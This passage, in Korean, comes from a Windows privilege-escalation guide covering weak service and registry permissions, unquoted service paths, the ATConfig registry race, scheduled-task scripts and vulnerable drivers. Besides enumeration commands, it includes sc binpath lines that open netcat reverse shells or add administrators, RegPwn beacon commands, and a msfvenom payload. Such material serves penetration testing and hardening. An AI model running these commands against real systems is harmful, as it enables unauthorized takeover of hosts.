서비스 트리거를 사용하면 명명된 파이프/RPC 엔드포인트 활동, ETW 이벤트, IP 사용 가능 여부, 장치 연결, GPO 새로 고침 등의 특정 조건이 발생할 때 Windows가 서비스를 시작하도록 할 수 있습니다. SERVICE_START 권한이 없어도 트리거를 작동시켜 권한 있는 서비스를 시작할 수 있는 경우가 많습니다. 열거 및 활성화 기법은 여기에서 확인하세요:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Visual Studio 진단 수집기 서비스

C/C++ 도구가 포함된 Visual Studio 설치에는 `VSStandardCollectorService150`이 포함될 수 있습니다. 이 진단 서비스는 `LocalSystem`으로 실행되도록 구성되어 있습니다. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/)은 정션과 개체 관리자 링크 경합을 이용해 서비스 DACL 초기화 대상을 리디렉션했습니다. 시연된 권한 상승에는 사용 가능한 Visual Studio Setup WMI Provider MSI 복구 경로와 해당 `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe` 대상도 필요했습니다. 이 구성 요소는 2024년 1월에 수정되었습니다.

수동으로 분류하려면 해당 서비스 하나의 계정과 바이너리 경로를 확인하고, Setup WMI 컴파일러 경로가 있는지 확인한 뒤, 설치된 구성 요소의 패치 상태를 검증하세요. 서비스 항목, Visual Studio 제품 버전 또는 컴파일러 파일만으로는 해당 호스트가 취약하다고 판단할 수 없습니다. 검사 과정에서 서비스를 시작하거나 복구를 실행할 필요는 없습니다.

서비스 목록 가져오기:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>권한

**sc**를 사용하여 서비스 정보를 가져올 수 있습니다.

```bash
sc qc <service_name>
```

각 서비스에 필요한 권한 수준을 확인하려면 _Sysinternals_ 의 **accesschk** 바이너리를 사용하는 것이 좋습니다.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

"Authenticated Users"가 서비스를 수정할 수 있는지 확인하는 것이 좋습니다:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[XP용 accesschk.exe는 여기에서 다운로드할 수 있습니다](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>서비스 사용

다음과 같은 오류가 발생하는 경우(예: SSDPSRV):

_시스템 오류 1058이 발생했습니다._\
_서비스가 사용하지 않도록 설정되어 있거나 연결된 사용 가능한 장치가 없으므로 서비스를 시작할 수 없습니다._

다음 명령을 사용하여 서비스를 활성화할 수 있습니다.

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**upnphost 서비스는 작동을 위해 SSDPSRV에 의존합니다(XP SP1의 경우).**

이 문제에 대한 **또 다른 해결 방법**은 다음을 실행하는 것입니다:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**서비스 바이너리 경로 수정**

"Authenticated users" 그룹에 서비스에 대한 **SERVICE_ALL_ACCESS** 권한이 있는 경우 서비스의 실행 파일 바이너리를 수정할 수 있습니다. **sc**를 사용하여 수정하고 실행하려면:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>서비스 다시 시작

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

다양한 권한을 통해 권한을 상승시킬 수 있습니다:

- **SERVICE_CHANGE_CONFIG**: 서비스 바이너리를 재구성할 수 있습니다.
- **WRITE_DAC**: 권한을 재구성하여 서비스 구성을 변경할 수 있습니다.
- **WRITE_OWNER**: 소유권을 획득하고 권한을 재구성할 수 있습니다.
- **GENERIC_WRITE**: 서비스 구성을 변경할 수 있는 권한을 상속합니다.
- **GENERIC_ALL**: 서비스 구성을 변경할 권한도 상속합니다.

이 취약점을 탐지하고 악용하려면 _exploit/windows/local/service_permissions_ 을 사용할 수 있습니다.

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>서비스 바이너리의 취약한 권한 설정

서비스가 **`LocalSystem`**, **`LocalService`**, **`NetworkService`** 또는 권한이 높은 도메인 계정으로 실행되지만, **권한이 낮은 사용자가 서비스 EXE 또는 상위 폴더를 수정할 수 있는 경우**, 서비스는 **바이너리를 교체하고 서비스를 다시 시작하여** 탈취할 수 있는 경우가 많습니다.

**서비스가 실행하는 바이너리를 수정할 수 있는지** 또는 바이너리가 위치한 폴더에 **쓰기 권한이 있는지** 확인하세요([**DLL 하이재킹**](dll-hijacking/index.html)).\
**wmic** (system32에는 없음)를 사용하면 서비스에서 실행되는 모든 바이너리를 확인할 수 있으며, **icacls**로 권한을 확인할 수 있습니다:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

**sc**와 **icacls**를 사용할 수도 있습니다:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

서비스 실행 파일 또는 해당 파일이 있는 디렉터리에 **`Everyone`**, **`BUILTIN\Users`** 또는 **`Authenticated Users`** 에 부여된 위험한 ACL이 있는지 확인합니다. 특히 **`(F)`**, **`(M)`**, 또는 **`(W)`** 권한을 확인합니다. 일반적인 악용 절차는 다음과 같습니다:<sup>[[27]](#references)</sup>

1. `sc qc <service_name>`을 사용해 서비스 계정과 실행 파일 경로를 확인합니다.
2. `icacls <path>`을 사용해 바이너리에 쓰기 권한이 있는지 확인합니다.
3. 서비스 바이너리를 페이로드 또는 유효한 악성 서비스 바이너리로 교체합니다.
4. `sc stop <service_name> && sc start <service_name>`을 사용해 서비스를 다시 시작하거나(또는 재부팅/서비스 트리거를 기다립니다).

유용한 자동화 검사:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> 서비스에서 일반 사용자의 재시작을 허용하지 않는 경우, 부팅 시 자동으로 시작되는지, 실패 시 다시 실행하는 동작이 설정되어 있는지, 또는 해당 서비스를 사용하는 애플리케이션을 통해 간접적으로 트리거할 수 있는지 확인합니다.

쓰기 가능한 서비스 EXE도 실행 중인 프로세스에 의해 여전히 잠겨 있을 수 있습니다. **.NET Framework 서비스**에 쓰기 가능한 인접 `<service>.exe.config`가 있으면, 잘못된 구성으로 인해 다음 재시작 시 CLR이 실패하고 `Main()`이 실행되기 전에 EXE의 잠금이 해제될 수 있습니다. 프로세스가 종료되면 바이너리를 교체할 수 있지만, 실행되려면 이후에 서비스를 시작해야 합니다. 이는 EXE를 교체하지 않고 쓰기 가능한 구성을 사용하는 [AppDomainManager 구성 하이재킹](dll-hijacking/index.html)의 대안입니다. 바이너리를 교체하려면 EXE에 대한 쓰기 권한도 필요하며, 관리 코드로 작성된 교체 파일을 시작하려면 유효한 구성이 필요합니다.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>서비스 레지스트리 수정 권한

서비스 레지스트리를 수정할 수 있는지 확인해야 합니다.\
다음과 같이 서비스 **레지스트리**에 대한 **권한**을 **확인**할 수 있습니다:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

원래 권한 검사는 다음과 같이 설명되었습니다:

**인증된 사용자** 또는 **NT AUTHORITY\INTERACTIVE** 에 `FullControl` 권한이 있는지 확인해야 합니다. 권한이 있다면 서비스에서 실행되는 바이너리를 변경할 수 있습니다.

특정 서비스 키에 대해 **Authenticated Users** 또는 **NT AUTHORITY\INTERACTIVE** 에 쓰기 가능한 레지스트리 권한이 있는지 검토합니다. ACL 항목만으로 유효한 액세스 권한이 입증되는 것은 아닙니다. 거부 항목, 현재 토큰 및 상속된 권한도 고려해야 합니다. 레지스트리 키 권한은 서비스 개체의 `SERVICE_CHANGE_CONFIG` 및 `SERVICE_START` 권한과 별개입니다. 권한 상승에는 사용 가능한 서비스 구성 필드, 서비스를 트리거하는 방법, 그리고 더 높은 권한의 서비스 ID도 필요합니다. Microsoft의 [레지스트리 키 권한](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) 및 [서비스 액세스 권한 참조](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)를 확인하세요.

실행되는 바이너리의 경로를 변경하려면:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>임의의 HKLM 값 쓰기로 이어지는 레지스트리 심볼릭 링크 경쟁 상태(ATConfig)

일부 Windows 접근성 기능은 사용자별 **ATConfig** 키를 만들며, 이 키는 나중에 **SYSTEM** 프로세스가 HKLM 세션 키로 복사합니다. 레지스트리 **심볼릭 링크 경쟁 상태**를 이용하면 이 권한 있는 쓰기를 **임의의 HKLM 경로**로 리디렉션하여, 임의의 HKLM **값 쓰기** 원시 기능을 얻을 수 있습니다.<sup>[[18]](#references)</sup>

키 위치(예: 화상 키보드 `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs`에는 설치된 접근성 기능이 나열됩니다.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>`에는 사용자가 제어하는 구성이 저장됩니다.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>`는 로그온/보안 데스크톱 전환 중에 생성되며 사용자가 쓸 수 있습니다.

악용 흐름(CVE-2026-24291 / ATConfig):

1. SYSTEM이 쓰도록 하려는 값을 **HKCU ATConfig**에 채웁니다.
2. 보안 데스크톱 복사를 트리거합니다(예: **LockWorkstation**). 그러면 AT 브로커 흐름이 시작됩니다.
3. `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`에 **oplock**을 설정해 **경쟁에서 승리**합니다. oplock이 트리거되면 **HKLM 세션 ATConfig** 키를 보호된 HKLM 대상에 대한 **레지스트리 링크**로 바꿉니다.
4. SYSTEM은 공격자가 선택한 값을 리디렉션된 HKLM 경로에 씁니다.

임의의 HKLM 값 쓰기 권한을 얻었으면 서비스 구성 값을 덮어써 권한 상승으로 이어갑니다.

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/명령줄)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

일반 사용자가 시작할 수 있는 서비스를 선택하고(예: **`msiserver`**), 쓰기 작업 후 이를 트리거합니다. **참고:** 공개된 익스플로잇 구현은 경쟁 상태 처리의 일부로 **워크스테이션을 잠급니다** .

도구 예시(RegPwn BOF / 독립 실행형):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>서비스 레지스트리의 AppendData/AddSubdirectory 권한

레지스트리에 대해 이 권한이 있으면 **해당 레지스트리 아래에 하위 레지스트리를 만들 수 있다**는 뜻입니다. Windows 서비스의 경우 이는 **임의의 코드를 실행하기에 충분합니다.**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>따옴표로 묶이지 않은 서비스 경로

실행 파일 경로가 따옴표로 묶여 있지 않으면 Windows는 공백 앞에서 끝나는 경로를 차례로 실행하려고 합니다.

예를 들어 경로가 `C:\Program Files\Some Folder\Service.exe`인 경우, Windows는 다음을 실행하려고 합니다:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

기본 제공 Windows 서비스에 속한 항목을 제외하고, 따옴표로 묶이지 않은 서비스 경로를 모두 나열합니다:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**metasploit으로** 이 취약점을 탐지하고 악용할 수 있습니다: `exploit/windows/local/trusted\_service\_path` metasploit으로 서비스 바이너리를 직접 만들 수도 있습니다:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>복구 작업

Windows에서는 서비스가 실패할 경우 수행할 작업을 지정할 수 있습니다. 이 기능이 바이너리를 가리키도록 구성될 수 있습니다. 이 바이너리를 교체할 수 있다면 권한 상승이 가능할 수 있습니다. 자세한 내용은 [공식 문서](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>)를 참조하세요.

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>예약된 작업의 스크립트 대상

`.bat` 또는 `.cmd` 파일을 사용해 `cmd.exe /c`를 실행하는 활성화된 작업의 경우, **작업 인수**에 지정된 스크립트와 `cmd.exe`를 확인하세요. PowerShell의 `-File`처럼 인터프리터에 명시적으로 전달된 파일 인수도 마찬가지로 확인하세요. 예약된 배치 파일에 PowerShell의 `-File` 호출이 그대로 포함되어 있다면, 참조된 스크립트의 ACL도 확인하세요. 변수, 조건문, 셸 명령 연결은 수동으로 추적해야 합니다. 호출자가 쓸 수 있는 스크립트나 상위 디렉터리가 다른 계정의 실행으로 이어지는 단서가 되려면, 구성된 작업 주체가 호출자와 다르고 작업이 실제로 해당 동작을 수행해야 합니다. 추가만 허용하는 ACL은 스크립트에서 문제가 될 수 있지만, 앞부분의 `exit`나 다른 제어 흐름으로 인해 추가된 줄이 실행되지 않을 수도 있습니다. 권한 상승을 주장하기 전에 유효 ACL, [작업 실행 컨텍스트](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), 작업 디렉터리, 트리거, 애플리케이션 제어 정책을 확인하세요. 인벤토리 확인 중에는 스크립트를 수정하거나 작업을 시작하지 마세요.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>액세스 가능한 파일의 명명된 스트림

NTFS에서는 읽을 수 있는 파일에 명명된 `:$DATA` 스트림이 있을 수 있으며, 일반적인 디렉터리 목록에는 그 내용이 표시되지 않습니다. 액세스 가능한 백업 또는 구성 파일 중 관련성이 있는 소수의 파일에 대해서는 내용을 열기 전에 스트림 **이름과 크기**를 확인하세요. Windows에서는 [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)를 통해 확인할 수 있으며, PowerShell에서는 [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item)을 사용할 수 있습니다. 비밀이 들어 있을 것 같은 스트림 이름은 단지 단서일 뿐입니다. 파일에 대한 유효 읽기 권한, 파일 시스템의 스트림 지원 여부, 스트림에 사용 가능한 자격 증명이 들어 있는지, 그리고 해당 자격 증명이 실제로 어떤 계정으로 인증되는지 확인하세요. 일상적인 열거 작업에서는 스트림을 재귀적으로 검색하거나 스트림 내용을 출력하지 마세요.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>예약된 Windows Driver Kit 도우미 입력 파일

선택 사항인 Windows Driver Kit에는 `StandaloneRunner.exe`가 포함되어 있습니다. 이 프로그램은 실행 디렉터리에서 `command.txt`, `reboot.rsf`, 프로젝트의 `working\rsf.rsf` 파일을 읽을 수 있습니다. 권한이 높은 계정으로 이 도우미를 시작하는 예약된 작업이나 서비스가 있으면, 도우미 실행 파일 자체가 보호되어 있더라도 권한이 낮은 사용자가 해당 입력 파일에 쓰기만 할 수 있으면 그 계정의 컨텍스트에서 명령을 실행할 수 있습니다. 권한이 높은 소비자를 확인하고 **두** 사이드카 파일을 모두 생성하거나 수정할 수 있는지도 확인하세요. 헬퍼만 발견하는 것으로는 충분하지 않습니다.

예약된 작업의 경우 작업 동작에 지정된 [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory)와 두 사이드카 경로의 ACL을 확인하세요. 작업에 작업 디렉터리가 지정되어 있지 않다면, 실행 파일의 디렉터리는 작업이 입력을 읽는 위치의 증거가 아니라 확인해 볼 단서일 뿐입니다. 프로젝트 작업 파일의 전제 조건도 충족되어야 합니다. SYSTEM으로 실행된다고 가정하지 말고 실제 작업 주체를 확인하세요.

## <span class="translation-source-anchor" id="applications"></span>애플리케이션

### <span class="translation-source-anchor" id="installed-applications"></span>설치된 애플리케이션

**바이너리의 권한** (바이너리 하나를 덮어써 권한을 상승시킬 수 있는지 확인)과 **폴더**의 권한([DLL 하이재킹](dll-hijacking/index.html))을 확인하세요.

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Checkmk Windows 에이전트 복구 경로

[CVE-2024-0670](https://checkmk.com/werk/16361)은 명령 파일을 `C:\Windows\Temp`에 기록한 뒤, 교체에 실패하면 미리 존재하던 쓰기 방지 파일을 실행했던 이전 버전의 Checkmk Windows 에이전트에 영향을 줍니다. 공급업체는 2.1.0p40, 2.2.0p23, 2.3.0b1 및 2.4.0b1에서 이 문제를 수정했습니다. 설치된 전체 패치 수준과 영향을 받는 에이전트 작업을 실행할 수 있는지 확인하세요. `2.1`과 같은 브랜치만 표시하는 레이블로는 취약 여부를 판단할 수 없습니다. 열거 작업에서는 파일을 만들거나 에이전트 명령을 실행하지 않고도 버전, 서비스 상태 및 Temp 권한을 확인할 수 있습니다.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>ADSelfService Plus SAML 서비스 검토

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html)은 ADSelfService Plus 빌드 6210 이하에 영향을 줬으며, 공급업체는 빌드 6211에서 이를 수정했습니다. 이 취약점은 SAML SSO가 **활성화되어 있거나 과거에 활성화된** 경우에만 관련이 있습니다. 따라서 설치된 제품 항목이나 서비스 경로는 취약성 판정이 아니라 조사 단서입니다. 정확한 빌드, SAML 구성 이력, 서비스의 네트워크 접근 가능 여부, 실행 계정을 확인하세요. 서비스를 통한 코드 실행은 해당 계정의 권한을 상속합니다. SYSTEM 권한으로 실행되려면 인스턴스가 SYSTEM 계정으로 실행되어야 합니다. 제품의 Backup 디렉터리에 있는 읽기 가능한 `OfflineBackup_*.ezip` 파일은 별도의 암호화 백업 단서일 뿐, 사용할 수 있는 자격 증명이나 이 SAML 취약점의 증거가 아닙니다. 일상적인 열거 작업 중에는 압축을 풀지 말고 경로와 접근 권한을 기록하세요.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Jenkins 컨트롤러와 도메인 계정의 경계

Windows Jenkins 컨트롤러에서는 작업을 생성하거나 구성할 권한과 작업을 시작할 권한을 구분하세요. [Jenkins 문서에 따르면 이 권한은 서로 별개인 `Job/Create`, `Job/Configure` 및 `Job/Build` 권한입니다](https://www.jenkins.io/doc/book/security/access-control/permissions/). 구성된 일정이나 원격 트리거를 통해 다른 빌드 경로가 생길 수 있지만, 활성화되어 있고 빌드가 실제로 실행되는지 확인하세요. 실행은 컨트롤러 또는 선택한 에이전트의 ID로 이루어지며, 저장된 자격 증명은 작업이 해당 범위에 접근할 수 있을 때만 사용할 수 있습니다. 별도로 `JENKINS_HOME` 메타데이터에 대한 접근 권한을 확인하세요. Jenkins는 자격 증명 자료와 암호화 키를 `credentials.xml`, `secrets/hudson.util.Secret` 및 `secrets/master.key`에 보관합니다([Jenkins 비밀 정보 저장소](https://www.jenkins.io/doc/developer/security/secrets/)). 해당 계정의 존재만으로는 비밀번호를 알 수 없습니다. 공유 출력에 비밀 정보를 표시하지 않고 **필수 파일에 대한 읽기 권한**과 별개의 계정 재사용 경로를 확인하세요. 해당 계정에 AD 사용자 개체의 `scriptPath` 쓰기 권한이 있다면, 대상 사용자로 실행되는 실제 로그온 또는 예약된 실행 주체가 쓰기 가능한 스크립트 경로를 사용하는지 확인한 후에야 사용자 간 실행으로 간주하세요. 추가 그룹 제어 권한은 유효한 AD 권한을 별도로 검증해야 합니다.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Azure Pipelines 자체 호스팅 에이전트 ID

Azure DevOps Server 또는 Azure Pipelines 프로젝트에서 파이프라인을 **만들거나 편집**할 권한과 파이프라인을 **대기열에 추가**하고 선택한 에이전트 풀을 사용할 권한을 구분하세요. [Microsoft는 파이프라인 권한](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops)과 [풀 권한 부여](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops)를 별도로 문서화합니다. 권한이 낮은 계정에서 스크립트 단계를 제출하고 해당 파이프라인을 자체 호스팅 Windows 에이전트에서 실행할 수 있다면, 해당 단계는 [에이전트에 구성된 운영 체제 계정](https://learn.microsoft.com/azure/devops/pipelines/agents/agents)으로 실행됩니다. 사용자 간 또는 SYSTEM 권한으로의 전환이라고 주장하기 전에 정확한 파이프라인, 브랜치/리소스 제한, 승인된 풀, 실행 가능한 작업, 에이전트 서비스 ID를 확인하세요. 에이전트가 설치되어 있거나 프로젝트 역할이 있거나 저장소에 쓰기 권한이 있다는 사실만으로는 단서에 불과합니다. 수동 열거 중에는 빌드를 시작하지 말고 권한과 로컬 서비스 메타데이터를 검토하세요.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Microsoft Entra Connect Sync 자격 증명

[Microsoft가 구분하는](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) **ADSync 서비스 계정**은 동기화 서비스를 실행하고 SQL 데이터베이스에 액세스하며, 구성된 동기화 기능에 따라 디렉터리 권한이 달라지는 **AD DS 커넥터 계정**을 구분합니다. 커넥터 자격 증명은 해당 데이터베이스에 암호화되어 저장되며, 키 자료는 [ADSync 서비스 계정의 DPAPI로 보호됩니다](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). 동기화 서비스가 설치되어 있거나, 로컬 관리자와 비슷한 이름의 그룹이 있거나, 데이터베이스를 볼 수 있다는 사실만으로는 복호화 가능한 자격 증명이나 도메인 권한 상승이 입증되지 않습니다. 실제 데이터베이스 읽기 권한, 서비스 계정 및 키 액세스, 설치 및 SQL 구성, 구성된 커넥터 ID, 해당 ID의 유효 AD 권한을 각각 검토하세요. 일상적인 열거에서는 서비스 및 액세스 메타데이터만 표시하고 저장된 비밀 정보를 쿼리하거나 출력하지 않아야 합니다.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>프린터 드라이버 지원 DLL 권한

설치된 프린터 드라이버는 지원 DLL을 `C:\ProgramData`에 보관하고 더 높은 권한의 인쇄 프로세스에서 로드할 수 있습니다. 프린터 WMI 열거가 거부되더라도 상위 디렉터리와 재분석 지점을 포함해 정확한 드라이버 디렉터리와 DLL ACL을 검토하세요. [Ricoh 프린터 드라이버 취약점 CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1)에서 보고된 경로는 `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`였습니다. [최초 공개 보고서](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/)에서는 `PrintIsolationHost.exe`가 DLL을 로드한다고 설명합니다. 쓰기 가능한 ACL은 단서에 불과합니다. 거부 항목 적용 후의 유효 쓰기 권한, 해당 드라이버의 설치 여부와 권한이 높은 ID로 해당 파일을 로드하는지, 공급업체의 업데이트된 드라이버나 보안 프로그램으로 설치가 수정되었는지를 확인하세요. 디렉터리 이름이나 드라이버 버전만으로 취약하다고 추정하지 마세요.

### <span class="translation-source-anchor" id="write-permissions"></span>쓰기 권한

구성 파일을 수정해 특정 파일을 읽을 수 있는지, 또는 관리자 계정으로 실행되는 바이너리(예약된 작업)를 수정할 수 있는지 확인하세요.

시스템에서 권한이 취약한 폴더/파일을 찾으려면 다음을 실행하세요:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Notepad++ 플러그인 자동 로드 지속성/실행

Notepad++는 `plugins` 하위 폴더에 있는 모든 플러그인 DLL을 자동으로 로드합니다. 쓰기 가능한 포터블/복사본 설치가 있다면 악성 플러그인을 넣어 실행할 때마다 `notepad++.exe` 내에서 코드가 자동 실행되도록 할 수 있습니다(`DllMain` 및 플러그인 콜백 포함).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>시작 시 실행

**다른 사용자가 실행할 레지스트리 항목이나 바이너리를 덮어쓸 수 있는지 확인하세요.**\
권한 상승에 활용할 만한 **자동 실행 위치**에 대해 자세히 알아보려면 **다음 페이지**를 **읽어보세요** :


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>드라이버

드라이버 메모리 손상 프리미티브와 프리미티브 실행 후 활용 사례는 [Windows 커널 연구 색인](../../binary-exploitation/windows-kernel-exploitation/README.md)부터 살펴보세요. 파일 작업 경쟁 상태와 접근 검사 버그는 아래에 계속 연결되어 있습니다.

**이상하거나 취약한 서드파티** 드라이버가 있는지 확인하세요.

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

드라이버가 임의의 커널 읽기/쓰기 기능을 노출한다면(설계가 부실한 IOCTL 처리기에서 흔함), 커널 메모리에서 SYSTEM 토큰을 직접 탈취해 권한을 상승시킬 수 있습니다.<sup>[[13]](#references)</sup> 단계별 기법은 여기에서 확인하세요:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

관련 Windows 커널 익스플로잇 자료:

